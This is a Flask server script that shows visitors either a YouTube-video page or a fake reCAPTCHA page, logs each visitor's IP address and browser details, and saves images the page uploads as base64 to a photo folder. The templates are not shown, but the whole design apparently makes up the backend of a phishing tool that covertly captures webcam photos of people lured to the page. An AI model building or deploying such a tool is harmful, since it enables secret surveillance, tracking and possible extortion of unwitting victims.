from flask import Flask, request, render_template, jsonify
import os, json, base64, uuid, sys, socket
from datetime import datetime, timezone

app = Flask(__name__, template_folder="wave")

# Determine mode from start.sh
mode = "normal"
if "--mode" in sys.argv:
    mode = sys.argv[sys.argv.index("--mode")+1]

# Load config
CONFIG_FILE = "config.json"
if not os.path.exists(CONFIG_FILE):
    cfg = {"video_url":"https://www.youtube.com/watch?v=S3mkmh18Zu0","photo_dir":"photos","recaptcha":False}
    with open(CONFIG_FILE,"w") as f:
        json.dump(cfg,f,indent=2)
else:
    with open(CONFIG_FILE) as f:
        cfg = json.load(f)

cfg["recaptcha"] = mode=="captcha"

os.makedirs(cfg["photo_dir"], exist_ok=True)
os.makedirs("ip", exist_ok=True)

def log_ip_device(info):
    with open("ip/log.txt", "a") as f:
        f.write(json.dumps(info) + "\n")

# Find free port
def get_free_port():
    s = socket.socket()
    s.bind(('',0))
    port = s.getsockname()[1]
    s.close()
    return port

PORT = get_free_port()
HOST = "0.0.0.0"

@app.route("/")
def index():
    log_ip_device({
        "ip": request.remote_addr,
        "agent": request.user_agent.string,
        "time": datetime.now(timezone.utc).isoformat()
    })
    if cfg["recaptcha"]:
        return render_template("indexrecaptcha.html")
    else:
        return render_template("indexyoutb.html")

@app.route("/upload", methods=["POST"])
def upload():
    img = request.json.get("image")
    if not img:
        return jsonify(error="no image"), 400
    _, b64 = img.split(",",1)
    data = base64.b64decode(b64)
    name = f"photo_{datetime.now().strftime('%Y%m%d_%H%M%S')}_{uuid.uuid4().hex[:6]}.png"
    with open(os.path.join(cfg["photo_dir"],name),"wb") as f:
        f.write(data)
    return jsonify(saved=name)

if __name__ == "__main__":
    print(f"[*] Flask running on http://{HOST}:{PORT}")
    app.run(host=HOST, port=PORT)
